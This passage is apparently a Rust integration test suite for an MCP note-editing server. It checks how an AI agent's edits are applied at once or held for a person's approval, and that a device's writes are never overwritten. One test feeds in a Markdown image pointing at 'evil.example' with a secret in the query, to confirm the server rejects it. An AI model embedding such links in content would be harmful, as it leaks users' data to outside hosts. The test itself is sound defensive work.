//! What agents change: at once or as a request, and never over what a device
//! wrote. With a real server behind it, and documents the editor sealed.

mod common;

use std::collections::BTreeMap;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU32, Ordering};
use std::sync::{Arc, Mutex};

use base64::prelude::{Engine, BASE64_STANDARD};
use common::{list, text, Fixture, ME};
use rmcp::model::{CallToolRequestParams, ClientConfig};
use rmcp::service::RunningService;
use rmcp::transport::streamable_http_client::StreamableHttpClientTransportConfig;
use rmcp::transport::StreamableHttpClientTransport;
use rmcp::{RoleClient, ServiceExt};
use serde_json::{json, Map, Value};
use yueditor_mcp::host::{Agent, Host, Info, Kind};
use yueditor_mcp::library::{Document, Index, Item, Library};
use yueditor_mcp::policy::Grant;
use yueditor_mcp::policy::OwnAction;
use yueditor_mcp::script::{self, Script};
use yueditor_mcp::tools::{endpoint, Names, STICKERS, TODOS};
use yueditor_mcp::vault::ContentKeys;
use yueditor_mcp::view::Source;
use yueditor_mcp::write::{Keep, NewItem, Writer};
use yueditor_server::storage::SqliteStore;
use yueditor_server::{Action, Error, ErrorCode, Policy, Result, ServerCore};

const NAMES: Names = Names {
    document: "note",
    documents: "notes",
    folder: Some(("notebook", "notebooks")),
    todos: Some("待办"),
    stickers: true,
};
const OWN: &[OwnAction] = &[TODOS[0], STICKERS[0]];
/// Long after everything in the fixture.
const NOW: i64 = 1_800_000_000_000;

struct Anyone;

impl yueditor_server::Host for Anyone {
    type Ctx = ();

    fn authorize(&self, (): &(), _: &str, _: Action) -> bool {
        true
    }

    fn policy(&self, _: &str) -> Policy {
        let mut policy = Policy::default();
        policy.limits.max_block_bytes = 32 << 20;
        policy
    }
}

type Files = Arc<Mutex<BTreeMap<String, Vec<u8>>>>;
/// Runs once, right before the next push of an agent.
type First = Mutex<Option<Box<dyn FnOnce() + Send>>>;

struct Disk {
    core: ServerCore<SqliteStore, Anyone>,
    files: Files,
    first: First,
}

impl Keep for Disk {
    fn push(&self, place: &str, doc: &str, body: &str) -> Result<String> {
        assert_eq!(place, ME);
        let first = self.first.lock().unwrap().take();
        if let Some(first) = first {
            first();
        }
        self.core.push(&(), &format!("{place}{doc}"), body)
    }

    fn put(&self, _: &str, name: &str, bytes: &[u8]) -> Result<()> {
        self.files.lock().unwrap().insert(name.into(), bytes.into());
        Ok(())
    }
}

struct App {
    grant: Mutex<String>,
    now: Mutex<i64>,
    wrapped: Vec<u8>,
}

impl Host for App {
    fn agent(&self, _: &[u8; 32]) -> Result<Option<Agent>> {
        Ok(Some(Agent {
            id: "a1".into(),
            name: "生活助手".into(),
            place: ME.into(),
            wrapped: self.wrapped.clone(),
            grant: Grant::parse_with(&self.grant.lock().unwrap(), OWN).unwrap_or_default(),
        }))
    }

    fn kind(&self, item: &Item) -> Kind {
        let word = |name: &str| item.props.get(name).and_then(Value::as_str).unwrap_or_default().to_owned();
        let is = |name: &str| item.props.get(name) == Some(&json!(true));
        let info = Info {
            title: word("name"),
            folder: item.props.get("notebookId").and_then(Value::as_str).map(Into::into),
            updated: item.props.get("updatedAt").and_then(Value::as_i64).unwrap_or_default(),
            pinned: is("pinned"),
            read_only: is("readOnly"),
            trashed: is("trashed"),
            inbox: is("inbox"),
            no_todos: is("noTodos"),
            ..Info::default()
        };
        match item.kind.as_str() {
            "note" => Kind::Document(info),
            "notebook" => Kind::Folder(info),
            _ => Kind::Other,
        }
    }

    fn item(&self, kind: &Kind, was: Option<&Item>) -> Option<(String, Map<String, Value>)> {
        let mut props = was.map(|item| item.props.clone()).unwrap_or_default();
        let name = match kind {
            Kind::Document(info) => {
                props.insert("notebookId".into(), info.folder.clone().into());
                props.insert("updatedAt".into(), info.updated.into());
                for (name, is) in
                    [("pinned", info.pinned), ("readOnly", info.read_only), ("trashed", info.trashed)]
                {
                    props.insert(name.into(), is.into());
                }
                if info.inbox {
                    props.insert("inbox".into(), true.into());
                }
                "note"
            }
            Kind::Folder(info) => {
                props.insert("name".into(), info.title.as_str().into());
                "notebook"
            }
            Kind::Other => return None,
        };
        Some((name.into(), props))
    }

    fn now(&self) -> i64 {
        *self.now.lock().unwrap()
    }
}

/// Opened a second time: another connection, as in an application.
struct Server {
    app: Arc<App>,
    disk: Arc<Disk>,
    keys: Arc<ContentKeys>,
    path: PathBuf,
    client: RunningService<RoleClient, ClientConfig>,
}

impl Drop for Server {
    fn drop(&mut self) {
        for more in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{more}", self.path.display()));
        }
    }
}

static COUNT: AtomicU32 = AtomicU32::new(0);

impl Server {
    async fn new(grant: Value) -> Self {
        Self::called(grant, NAMES).await
    }

    async fn called(grant: Value, names: Names) -> Self {
        let fixture = Fixture::new();
        let number = COUNT.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!("yueditor-mcp-{}-{number}.db", std::process::id()));
        let store = fixture.fill(SqliteStore::open(&path).unwrap());
        let files: Files = Arc::new(Mutex::new(fixture.files.clone()));
        let disk =
            Arc::new(Disk { core: ServerCore::new(store, Anyone), files: files.clone(), first: Mutex::default() });
        let app = Arc::new(App {
            grant: Mutex::new(grant.to_string()),
            now: Mutex::new(NOW),
            wrapped: common::bytes(&fixture.json["wrapped"]),
        });
        let source = Source {
            store: Arc::new(SqliteStore::open(&path).unwrap()),
            fetch: Arc::new(move |_, name| {
                let found = files.lock().unwrap().get(name).cloned();
                found.ok_or_else(|| Error::new(ErrorCode::NotFound, "No such file"))
            }),
            script: Arc::new(
                Script::with_threads(1, Some(&[script::TODOS, script::TIMETABLE, script::BOARD].join("\n"))).unwrap(),
            ),
            keep: Some(disk.clone()),
            ledger: Arc::default(),
        };
        let (endpoint, _) = endpoint(app.clone(), source, names).unwrap();
        let router = axum::Router::new().nest("/mcp", endpoint.router());
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let at = listener.local_addr().unwrap();
        tokio::spawn(async move {
            axum::serve(listener, router.into_make_service_with_connect_info::<SocketAddr>()).await.unwrap();
        });
        let key = text(&fixture.json["agent"]);
        let config = StreamableHttpClientTransportConfig::with_uri(format!("http://{at}/mcp")).auth_header(key);
        let client =
            ClientConfig::default().serve(StreamableHttpClientTransport::from_config(config)).await.unwrap();
        Self { app, disk, keys: Arc::new(fixture.keys()), path, client }
    }

    async fn call(&self, tool: &'static str, args: Value) -> (bool, Value) {
        let args = args.as_object().cloned().unwrap();
        let result = self.client.call_tool(CallToolRequestParams::new(tool).with_arguments(args)).await.unwrap();
        let whole = serde_json::to_value(&result).unwrap();
        (result.is_error == Some(false), result.structured_content.unwrap_or(whole["content"][0]["text"].clone()))
    }

    async fn ok(&self, tool: &'static str, args: Value) -> Value {
        let (ok, said) = self.call(tool, args).await;
        assert!(ok, "{tool}: {said}");
        said
    }

    async fn error(&self, tool: &'static str, args: Value) -> String {
        let (ok, said) = self.call(tool, args).await;
        assert!(!ok, "{tool}: {said}");
        text(&said).to_owned()
    }

    fn grant(&self, grant: Value) {
        *self.app.grant.lock().unwrap() = grant.to_string();
    }

    fn later(&self, milliseconds: i64) {
        *self.app.now.lock().unwrap() += milliseconds;
    }

    /* As a device sees and writes it. */

    fn library<T>(&self, work: impl FnOnce(Library<'_>) -> T) -> T {
        device(&self.disk, &self.keys, work)
    }

    fn item(&self, id: &str) -> Item {
        let items = self.library(|library| library.items().unwrap());
        items.into_iter().find(|item| item.id == id).unwrap()
    }

    fn document(&self, id: &str) -> Document {
        let item = self.item(id);
        self.library(|library| library.document(&item).unwrap().unwrap())
    }

    fn block(&self, note: &str, id: &str) -> Value {
        let blocks = self.document(note).blocks;
        blocks.into_iter().find(|block| block["id"] == id).unwrap_or_default()
    }

    fn requests(&self) -> Index {
        self.library(|library| library.named("requests").index().unwrap())
    }

    /// A person decides about a request.
    fn decide(&self, id: &str, name: &str, value: Value) {
        let index = self.library(|library| library.named("requests").index_light().unwrap());
        let mut item = index.items.iter().find(|item| item.id == id).unwrap().clone();
        item.props.insert(name.into(), value);
        item.props.insert("decidedAt".into(), json!(5));
        let marks: Vec<_> = index.marks.iter().filter(|mark| mark.block == id).cloned().collect();
        self.library(|library| {
            let writer = Writer { library: library.named("requests"), keep: &*self.disk };
            writer.items(&index, &[NewItem { item: &item, cursor: None, marks: &marks }]).unwrap().unwrap();
        });
    }

    /// Someone writes in a note on a device.
    fn write(&self, note: &str, block: &str, words: &str) {
        write(&self.disk, &self.keys, note, block, words, self.app.now());
    }

    /// The blocks are others on a device; it says when.
    fn edit(&self, note: &str, now: i64, work: impl FnOnce(&mut Vec<Value>)) {
        edit(&self.disk, &self.keys, note, now, work);
    }

    /// Something is true of a note or a notebook.
    fn set(&self, id: &str, name: &str, value: Value) {
        let index = self.library(|library| library.index().unwrap());
        let mut item = index.items.iter().find(|item| item.id == id).unwrap().clone();
        item.props.insert(name.into(), value);
        let new = NewItem { item: &item, cursor: None, marks: &[] };
        self.library(|library| Writer { library, keep: &*self.disk }.items(&index, &[new]).unwrap().unwrap());
    }
}

fn device<T>(disk: &Disk, keys: &ContentKeys, work: impl FnOnce(Library<'_>) -> T) -> T {
    let fetch = |name: &str| {
        let found = disk.files.lock().unwrap().get(name).cloned();
        found.ok_or_else(|| Error::new(ErrorCode::NotFound, "No such file"))
    };
    work(Library::new(disk.core.storage(), ME, keys, &fetch))
}

fn write(disk: &Disk, keys: &ContentKeys, note: &str, block: &str, words: &str, now: i64) {
    edit(disk, keys, note, now, |blocks| {
        blocks.iter_mut().find(|it| it["id"] == block).unwrap()["content"] = json!([{ "text": words }]);
    });
}

fn edit(disk: &Disk, keys: &ContentKeys, note: &str, now: i64, work: impl FnOnce(&mut Vec<Value>)) {
    device(disk, keys, |library| {
        let index = library.index().unwrap();
        let mut item = index.items.iter().find(|item| item.id == note).unwrap().clone();
        let was = library.document_light(&item).unwrap().unwrap();
        let mut blocks = was.blocks.clone();
        work(&mut blocks);
        let writer = Writer { library, keep: disk };
        let doc = item.doc.clone().unwrap();
        let cursor = writer.document(&doc, &was, &blocks, &was.marks).unwrap().unwrap();
        item.props.insert("updatedAt".into(), now.into());
        writer.items(&index, &[NewItem { item: &item, cursor: Some(&cursor), marks: &[] }]).unwrap().unwrap();
    });
}

fn words(block: &Value) -> String {
    block["content"].as_array().into_iter().flatten().filter_map(|run| run["text"].as_str()).collect()
}

fn free() -> Value {
    json!({ "preset": "free" })
}

fn ask() -> Value {
    json!({ "preset": "ask" })
}

#[tokio::test]
async fn at_once_and_only_what_it_is_about() {
    let server = Server::new(free()).await;
    let before = server.document("n1");
    let files = server.disk.files.lock().unwrap().len();
    let said = server
        .ok(
            "edit_note",
            json!({ "id": "n1", "why": "日期定了", "edits": [
                { "old": "旅行计划", "new": "去京都的旅行计划" },
                { "old": "，再到", "new": "，然后到", "why": "顺一点" },
            ] }),
        )
        .await;
    assert_eq!(said["status"], "applied");
    let kinds: Vec<_> = list(&said["changes"]).iter().map(|it| (text(&it["block"]), text(&it["kind"]))).collect();
    assert_eq!(kinds, [("h", "modified"), ("p1", "modified")]);

    let after = server.document("n1");
    assert_eq!(words(&server.block("n1", "h")), "去京都的旅行计划 🧳");
    let ids =
        |document: &Document| document.blocks.iter().map(|it| text(&it["id"]).to_owned()).collect::<Vec<_>>();
    assert_eq!(ids(&before), ids(&after));
    let changed = |id: &str| id == "h" || id == "p1";
    for (was, is) in before.blocks.iter().zip(&after.blocks).filter(|(it, _)| !changed(text(&it["id"]))) {
        assert_eq!(was, is);
    }
    // The formatting in the changed one is still there.
    let p1 = server.block("n1", "p1");
    assert!(list(&p1["content"]).iter().any(|run| run["text"] == "京都" && run["marks"]["bold"] == true));

    // The answer has the new `rev`, and the item says when.
    assert_eq!(server.ok("read_note", json!({ "id": "n1" })).await["rev"], said["rev"]);
    let item = server.item("n1");
    assert_eq!(item.props["updatedAt"], NOW);
    assert_eq!(item.props["notebookId"], "b1");
    // A device knows by the cursor that there is something to fetch.
    let index = server.library(|library| library.index().unwrap());
    assert_eq!(index.cursors["n1"], after.stand.cursor);

    // It was kept before, with everything, and once is enough.
    let versions = server.library(|library| library.versions(&item).unwrap());
    let kept: Vec<_> = versions.iter().filter(|it| it.created_by.as_deref() == Some("生活助手")).collect();
    assert_eq!((kept.len(), kept[0].automatic, kept[0].blocks), (1, true, before.blocks.len() as u64));
    let content = server.library(|library| library.version(&item, &kept[0].id).unwrap().unwrap());
    assert_eq!(content, before.blocks);
    // Not one picture was sent again.
    let more = server.disk.files.lock().unwrap().len() - files;
    assert!(more <= 1, "{more} files");
    server.ok("append_to_note", json!({ "id": "n1", "markdown": "- [ ] 订票\n- [ ] 换钱", "why": "待办" })).await;
    assert_eq!(server.library(|library| library.versions(&item).unwrap()).len(), versions.len());
    let last: Vec<_> = server.document("n1").blocks.iter().rev().take(2).map(words).collect();
    assert_eq!(last, ["换钱", "订票"]);

    // People see what was done.
    let done = server.requests().items;
    assert_eq!(done.len(), 2);
    assert!(done.iter().all(|it| it.props["about"] == "done" && it.props["by"] == "生活助手"));
}

#[tokio::test(flavor = "multi_thread")]
async fn decided_in_part() {
    let server = Server::new(ask()).await;
    let edits = json!([{ "old": "旅行计划", "new": "去京都" }, { "old": "很长的一段，压缩以后更小。", "new": "短。", "all": true }]);
    let said = server.ok("edit_note", json!({ "id": "n1", "why": "日期定了", "edits": edits })).await;
    server.decide(text(&said["request"]), "decisions", json!({ "c1": { "accepted": true } }));
    let all = server.ok("get_requests", json!({ "waiting": true })).await;
    let it = &all["requests"][0];
    assert_eq!(it["status"], "partly_decided");
    assert_eq!(
        (&it["changes"][0]["status"], &it["changes"][1]["status"]),
        (&json!("accepted"), &json!("pending"))
    );
}

#[tokio::test]
async fn words_by_a_rule() {
    let server = Server::new(ask()).await;
    let before = server.document("n1");
    let rule = |preview: bool| json!({ "id": "n1", "why": "统一", "preview": preview, "words": [{ "from": "京都", "to": "大阪" }] });
    let found = server.ok("replace_words", rule(true)).await;
    let places = found["places"].as_u64().unwrap();
    assert!(places >= 1, "{found}");
    assert_eq!(found["words"], json!([{ "from": "京都", "times": places }]));
    assert!(text(&found["examples"][0]["text"]).contains("[[京都]]"));
    assert_eq!(server.document("n1").blocks, before.blocks);
    assert!(server.ok("get_requests", json!({ "waiting": true })).await["requests"]
        .as_array()
        .unwrap()
        .is_empty());

    let said = server.ok("replace_words", rule(false)).await;
    assert_eq!(
        (&said["status"], said["changes"].as_array().unwrap().len() as u64),
        (&json!("pending"), found["blocks"].as_u64().unwrap())
    );
    let none = json!({ "id": "n1", "why": "x", "words": [{ "from": "没有这个词", "to": "x" }] });
    assert!(server.error("replace_words", none).await.contains("None of these words"));
}

#[tokio::test]
async fn asked_for_and_decided() {
    let server = Server::new(ask()).await;
    let before = server.document("n1");
    let said = server
        .ok(
            "edit_note",
            json!({ "id": "n1", "why": "日期定了", "edits": [
                { "old": "旅行计划", "new": "去京都", "together": "名字" },
                { "old": "很长的一段，压缩以后更小。", "new": "短。", "all": true, "together": "名字" },
            ] }),
        )
        .await;
    assert_eq!(said["status"], "pending");
    let request = text(&said["request"]).to_owned();
    assert_eq!(server.document("n1"), before);
    let stored = server.requests().items.remove(0);
    let changes = list(&stored.props["changes"]);
    assert_eq!(changes.len(), 2);
    assert_eq!(changes[0]["group"], changes[1]["group"]);
    assert_eq!(changes[0]["before"], before.blocks[0]);
    assert_eq!(stored.props["why"], "日期定了");

    // What it asked for can be read, and changed further: that takes its place.
    let proposed = server.ok("read_note", json!({ "id": "n1", "view": "proposed" })).await;
    assert_eq!(proposed["blocks"][0]["markdown"], "# 去京都 🧳");
    let now = server.ok("read_note", json!({ "id": "n1" })).await;
    assert_eq!(now["blocks"][0]["markdown"], "# 旅行计划 🧳");
    let next = server
        .ok("edit_note", json!({ "id": "n1", "why": "再改", "edits": [{ "old": "去京都", "new": "去大阪" }] }))
        .await;
    let second = text(&next["request"]).to_owned();
    let all = server.ok("get_requests", json!({})).await;
    let of = |id: &str| list(&all["requests"]).iter().find(|it| it["request"] == id).unwrap().clone();
    assert_eq!(list(&of(&request)["changes"]).len(), 1);
    assert_eq!(list(&of(&second)["changes"]).len(), 1);
    let stored = server.requests().items.into_iter().find(|it| it.id == second).unwrap();
    // Compared with the document as it is, not with what was asked for before.
    assert_eq!(words(&stored.props["changes"][0]["before"]), "旅行计划 🧳");
    assert_eq!(words(&stored.props["changes"][0]["after"]), "去大阪 🧳");

    // Back to what it is: nothing is left of that request.
    server
        .ok("edit_note", json!({ "id": "n1", "why": "算了", "edits": [{ "old": "去大阪", "new": "旅行计划" }] }))
        .await;
    let gone = server.ok("get_requests", json!({ "request": second })).await;
    assert_eq!(gone["requests"][0]["status"], "withdrawn");

    // One is decided, and it does not come back as something that waits.
    server.decide(&request, "decisions", json!({ "c2": { "accepted": true, "edited": true } }));
    let all = server.ok("get_requests", json!({ "request": request })).await;
    assert_eq!(all["requests"][0]["status"], "decided");
    assert_eq!(all["requests"][0]["changes"][0]["status"], "accepted_with_changes");
    assert_eq!(list(&server.ok("get_requests", json!({ "waiting": true })).await["requests"]).len(), 0);
    let error = server.error("withdraw_request", json!({ "request": request })).await;
    assert!(error.contains("decided"), "{error}");
    server.error("withdraw_request", json!({ "request": "nobody" })).await;
}

#[tokio::test]
async fn pictures_are_the_same_wherever_they_go() {
    let server = Server::new(ask()).await;
    let files = server.disk.files.lock().unwrap().len();
    let read = server.ok("read_note", json!({ "id": "n1" })).await;
    let of = |id: &str| {
        let block = list(&read["blocks"]).iter().find(|it| it["id"] == id).unwrap();
        text(&block["markdown"]).to_owned()
    };
    assert_eq!(of("pic"), "![照片](yueditor:file/pic)");
    let said = server
        .ok(
            "update_blocks",
            json!({ "id": "n1", "rev": read["rev"], "why": "图片", "edits": [
                { "do": "set", "block": "pic", "markdown": "![海边的照片](yueditor:file/pic)" },
                { "do": "move", "blocks": ["file"], "after": "start" },
                { "do": "insert", "after": "h", "markdown": "![同一张](yueditor:file/pic)" },
                { "do": "delete", "blocks": ["code"] },
            ] }),
        )
        .await;
    assert_eq!(list(&said["changes"]).len(), 4);
    let changes = server.requests().items.remove(0).props["changes"].clone();
    let change = |id: &str| {
        let is = |it: &&Value| it["before"]["id"] == id || it["after"]["id"] == id;
        list(&changes).iter().find(is).unwrap().clone()
    };
    let was = server.block("n1", "pic");
    let pic = change("pic");
    assert_eq!(pic["before"], was);
    // The picture is whole, and what Markdown does not say is still there.
    assert_eq!(pic["after"]["props"]["src"], was["props"]["src"]);
    assert_eq!(
        (&pic["after"]["props"]["alt"], &pic["after"]["props"]["width"]),
        (&json!("海边的照片"), &json!(0.5))
    );
    let file = change("file");
    assert_eq!((&file["moved"], &file["after"]), (&json!(true), &server.block("n1", "file")));
    let new = list(&said["changes"]).iter().find(|it| it["kind"] == "added").unwrap();
    assert_eq!(change(text(&new["block"]))["after"]["props"]["src"], was["props"]["src"]);
    assert!(change("code").get("after").is_none());
    // The names of files say what is in them: none was sent twice.
    assert!(server.disk.files.lock().unwrap().len() - files <= 1);

    let error = |markdown: &str| json!({ "id": "n1", "rev": read["rev"], "why": "x", "edits": [{ "do": "insert", "after": "h", "markdown": markdown }] });
    let web = server.error("update_blocks", error("![x](https://evil.example/?q=secret)")).await;
    assert!(web.contains("add_file"), "{web}");
    let none = server.error("update_blocks", error("![x](yueditor:file/board)")).await;
    assert!(none.contains("There is no"), "{none}");
    let name = "0123456789abcdef".repeat(4);
    server.error("update_blocks", error(&format!("![x](yueditor:file/{name})"))).await;

    let added = server
        .ok(
            "add_file",
            json!({ "id": "n1", "name": "点", "type": "image/png", "base64": "AAAA", "after": "h", "why": "图" }),
        )
        .await;
    assert_eq!(added["status"], "pending");

    // Its words are enough where it is text.
    server.grant(free());
    let words = "名,价\n茶,3\n";
    let sheet = json!({ "id": "n1", "name": "价目.csv", "type": "text/csv", "text": words, "why": "x" });
    let added = server.ok("add_file", sheet).await;
    let file = server.ok("get_file", json!({ "id": "n1", "block": added["changes"][0]["block"] })).await;
    assert_eq!((text(&file["content"]), &file["whole"]), (words, &json!(true)), "{file}");
    let both = json!({ "id": "n1", "name": "a", "type": "text/csv", "text": "a", "base64": "YQ==", "why": "x" });
    let neither = json!({ "id": "n1", "name": "a", "type": "text/csv", "why": "x" });
    for wrong in [both, neither] {
        assert!(server.error("add_file", wrong).await.contains("one of the two"));
    }

    // Not yet, and it is said so that nobody guesses.
    server.grant(free());
    let pdf = json!({ "id": "n1", "name": "合同.pdf", "type": "application/pdf", "base64": "JVBERi0=", "after": "h", "why": "x" });
    let added = server.ok("add_file", pdf).await;
    let file = server.ok("get_file", json!({ "id": "n1", "block": added["changes"][0]["block"] })).await;
    assert_eq!((&file["type"], &file["size"]), (&json!("application/pdf"), &json!(5)));
    assert!(text(&file["note"]).contains("cannot be read yet"), "{file}");
}

#[tokio::test]
async fn how_things_look() {
    let server = Server::new(ask()).await;
    let rev = server.ok("read_note", json!({ "id": "n1" })).await["rev"].clone();
    let ask = |edits: Value| json!({ "id": "n1", "rev": rev, "why": "好看", "edits": edits });
    let edits = json!([
        { "blocks": ["pic"], "width": 62.5, "align": "right" },
        { "blocks": ["h"], "text": "旅行", "color": "blue", "size": 32, "weight": 300, "why": "醒目" },
        { "blocks": ["t"], "cells": "A1", "background": "yellow", "header_row": true, "inner_borders": false },
    ]);
    let said = server.ok("format_blocks", ask(edits)).await;
    assert_eq!((said["status"].as_str(), list(&said["changes"]).len()), (Some("pending"), 3), "{said}");
    let proposed = server.ok("read_note", json!({ "id": "n1", "view": "proposed" })).await;
    let of = |id: &str| {
        let block = list(&proposed["blocks"]).iter().find(|it| it["id"] == id).unwrap();
        text(&block["markdown"]).to_owned()
    };
    assert_eq!(of("pic"), r#"<p align="right"><img src="yueditor:file/pic" alt="照片" width="62.5%"></p>"#);
    assert!(of("h").contains(r#"<span style="color: #245bdb; font-size: 32px; font-weight: 300">旅行</span>"#), "{}", of("h"));
    assert!(of("t").ends_with("<!-- table: header-row; no-inner-borders; fill #ffd00059 A1 -->"), "{}", of("t"));

    let not = server.error("format_blocks", ask(json!([{ "blocks": ["h"], "width": 5 }]))).await;
    assert!(not.contains("`width` is nothing that h"), "{not}");
    server.error("format_blocks", ask(json!([{ "blocks": ["pic"], "width": 500 }]))).await;
    server.error("format_blocks", ask(json!([{ "blocks": ["nobody"], "bold": true }]))).await;
}

fn png(width: u32, height: u32) -> Vec<u8> {
    let mut bytes = Vec::new();
    let dot = |x, _| image::Rgb([(x * 255 / width) as u8, 0, 0]);
    let picture = image::DynamicImage::from(image::RgbImage::from_fn(width, height, dot));
    picture.write_to(&mut std::io::Cursor::new(&mut bytes), image::ImageFormat::Png).unwrap();
    bytes
}

#[tokio::test]
async fn a_picture_is_cut_where_it_is() {
    let server = Server::new(free()).await;
    let base64 = BASE64_STANDARD.encode(png(40, 20));
    let file = json!({ "id": "n1", "name": "天", "type": "image/png", "base64": base64, "why": "x" });
    let added = server.ok("add_file", file).await;
    let id = text(&added["changes"][0]["block"]).to_owned();
    assert_eq!(added["status"], "applied", "{added}");

    server.grant(ask());
    let crop = |more: Value| {
        let mut args = json!({ "id": "n1", "rev": added["rev"], "block": id, "why": "只留右边" });
        args.as_object_mut().unwrap().extend(more.as_object().cloned().unwrap());
        args
    };
    let said = server.ok("crop_picture", crop(json!({ "left": 50, "turn": 90 }))).await;
    assert_eq!((&said["status"], list(&said["changes"]).len()), (&json!("pending"), 1), "{said}");
    let change = server.requests().items.remove(0).props["changes"][0].clone();
    assert_eq!((&change["after"]["id"], &change["after"]["props"]["alt"]), (&json!(id), &json!("天")));
    let made = text(&change["after"]["props"]["src"]).strip_prefix("data:image/png;base64,").unwrap();
    let made = image::load_from_memory(&BASE64_STANDARD.decode(made).unwrap()).unwrap();
    assert_eq!((made.width(), made.height()), (20, 20));

    for (more, words) in [
        (json!({}), "whole picture"),
        (json!({ "ratio": "wide" }), "`ratio`"),
        (json!({ "left": 99 }), "in percent"),
        (json!({ "block": "h", "turn": 90 }), "not a picture"),
        // Not a picture at all, whatever it says it is.
        (json!({ "block": "pic", "turn": 90 }), "cannot be cut"),
    ] {
        let error = server.error("crop_picture", crop(more)).await;
        assert!(error.contains(words), "{error}");
    }
}

#[tokio::test]
async fn stickers_by_their_names() {
    let mut grant = ask();
    let server = Server::new(grant.clone()).await;
    // Nobody named it: a key from before cannot do more than it could.
    let tools = server.client.list_all_tools().await.unwrap();
    assert!(!tools.iter().any(|tool| tool.name.contains("sticker")));
    grant["rules"] = json!([{ "set": { "stickers.use": "auto" } }]);
    server.grant(grant);
    let one = json!({ "id": "s1", "name": "鱼", "pack": "" });
    assert_eq!(server.ok("list_stickers", json!({})).await, json!({ "stickers": [one], "total": 1 }));
    assert!(server.ok("list_stickers", json!({ "query": "猫" })).await["note"].is_string());
    assert_eq!(server.ok("list_stickers", json!({ "unnamed": true })).await["total"], 0);
    let seen = server.ok("look_at_stickers", json!({ "stickers": ["s1"] })).await;
    assert_eq!(seen["stickers"], json!([{ "id": "s1", "name": "鱼" }]));

    let place =
        json!({ "id": "n1", "sticker": "s1", "after": "h", "width": 30, "align": "center", "why": "好玩" });
    let said = server.ok("add_sticker", place).await;
    assert_eq!((&said["status"], list(&said["changes"]).len()), (&json!("pending"), 1), "{said}");
    let new = text(&said["changes"][0]["block"]).to_owned();
    let proposed = server.ok("read_note", json!({ "id": "n1", "view": "proposed" })).await;
    let block = list(&proposed["blocks"]).iter().find(|it| it["id"] == new).unwrap();
    let markdown = format!(r#"<img src="yueditor:file/{new}" alt="鱼" width="30%" data-sticker="line center">"#);
    assert_eq!(block["markdown"], markdown);
    server.error("add_sticker", json!({ "id": "n1", "sticker": "s2", "why": "x" })).await;

    // A person named it, and it stays so.
    let name = |name: &str| json!({ "names": [{ "sticker": "s1", "name": name }] });
    assert!(server.error("name_stickers", name("大鱼")).await.contains("has a name already"));
    server.library(|library| {
        let library = library.named("stickers");
        let index = library.index().unwrap();
        let mut one = index.items[0].clone();
        one.props.insert("name".into(), "IMG_2034".into());
        let mut pack = Item { id: "p1".into(), kind: "pack".into(), props: Map::new(), doc: None };
        pack.props.insert("name".into(), "海里".into());
        pack.props.insert("stickers".into(), json!(["gone", "s1"]));
        let items = [&one, &pack].map(|item| NewItem { item, cursor: None, marks: &[] });
        Writer { library, keep: &*server.disk }.items(&index, &items).unwrap().unwrap();
    });
    let listed = server.ok("list_stickers", json!({ "query": "海里" })).await;
    let one = json!({ "id": "s1", "name": "IMG_2034", "pack": "海里", "unnamed": true });
    assert_eq!(listed["stickers"], json!([one]));
    assert!(server.error("name_stickers", name("图片 2")).await.contains("says nothing either"));
    assert_eq!(server.ok("name_stickers", name(" 小鱼  你好 ")).await["named"], 1);
    server.library(|library| {
        let library = library.named("stickers");
        let index = library.index().unwrap();
        let one = index.items.iter().find(|item| item.id == "s1").unwrap();
        assert_eq!((&one.props["name"], index.cursors.contains_key("s1")), (&json!("小鱼 你好"), true));
        assert!(library.document(one).unwrap().is_some());
    });
}

#[tokio::test]
async fn what_a_person_should_see_first() {
    let server = Server::new(free()).await;
    let edit = |old: &str, new: &str| json!({ "id": "n1", "why": "x", "edits": [{ "old": old, "new": new }] });
    let because = |said: &Value| {
        assert_eq!(said["status"], "pending", "{said}");
        text(&said["note"]).to_owned()
    };
    // Much of the text; a picture; what is no text at all.
    let long = "很长的一段，压缩以后更小。".repeat(60);
    assert!(because(&server.ok("edit_note", edit(&long, "短")).await).contains("much of the text"));
    let rev = server.ok("read_note", json!({ "id": "n1" })).await["rev"].clone();
    for block in ["pic", "t"] {
        let said = server
            .ok(
                "update_blocks",
                json!({ "id": "n1", "rev": rev, "why": "x", "edits": [{ "do": "delete", "blocks": [block] }] }),
            )
            .await;
        assert!(because(&said).contains("would go"));
    }
    // Someone is writing.
    server.write("n1", "p1", "我正在写");
    assert!(because(&server.ok("edit_note", edit("旅行计划", "计划")).await).contains("just now"));
    server.later(3 * 60 * 1000);
    let done = server.ok("edit_note", edit("我正在写", "我写完了")).await;
    assert_eq!(done["status"], "applied");
    // The agent's own writing is not someone's.
    assert_eq!(server.ok("edit_note", edit("我写完了", "写完了")).await["status"], "applied");
    // All of it anew is always asked about.
    let whole = json!({ "id": "n1", "rev": server.ok("read_note", json!({ "id": "n1" })).await["rev"], "markdown": "# 新的", "why": "x" });
    assert_eq!(server.ok("replace_note", whole).await["status"], "pending");
    // Read-only, which it may set but then not write.
    server.ok("update_notes", json!({ "ids": ["n4"], "read_only": true, "why": "x" })).await;
    server.later(3 * 60 * 1000);
    let said = server.ok("append_to_note", json!({ "id": "n4", "markdown": "x", "why": "x" })).await;
    assert!(because(&said).contains("read-only"));
}

#[tokio::test]
async fn nothing_is_written_over_a_device() {
    let server = Server::new(free()).await;
    let first = |server: &Server, note: &'static str, block: &'static str, words: &'static str, now: i64| {
        let (disk, keys) = (server.disk.clone(), server.keys.clone());
        *server.disk.first.lock().unwrap() = Some(Box::new(move || write(&disk, &keys, note, block, words, now)));
    };
    // Between reading and writing: another block. Both stay. The first push is the
    // version, so one is made before.
    server
        .ok("edit_note", json!({ "id": "n1", "why": "x", "edits": [{ "old": "旅行计划", "new": "计划一" }] }))
        .await;
    first(&server, "n1", "p2", "手机上写的", 7);
    let said = server
        .ok("edit_note", json!({ "id": "n1", "why": "x", "edits": [{ "old": "计划一", "new": "计划二" }] }))
        .await;
    assert_eq!(said["status"], "applied");
    assert_eq!(words(&server.block("n1", "p2")), "手机上写的");
    assert_eq!(words(&server.block("n1", "h")), "计划二 🧳");

    // The same words: it is told, and nothing is done.
    first(&server, "n1", "h", "标题换了", 8);
    let error = server
        .error("edit_note", json!({ "id": "n1", "why": "x", "edits": [{ "old": "计划二", "new": "计划三" }] }))
        .await;
    assert!(error.contains("not there as it is now"), "{error}");
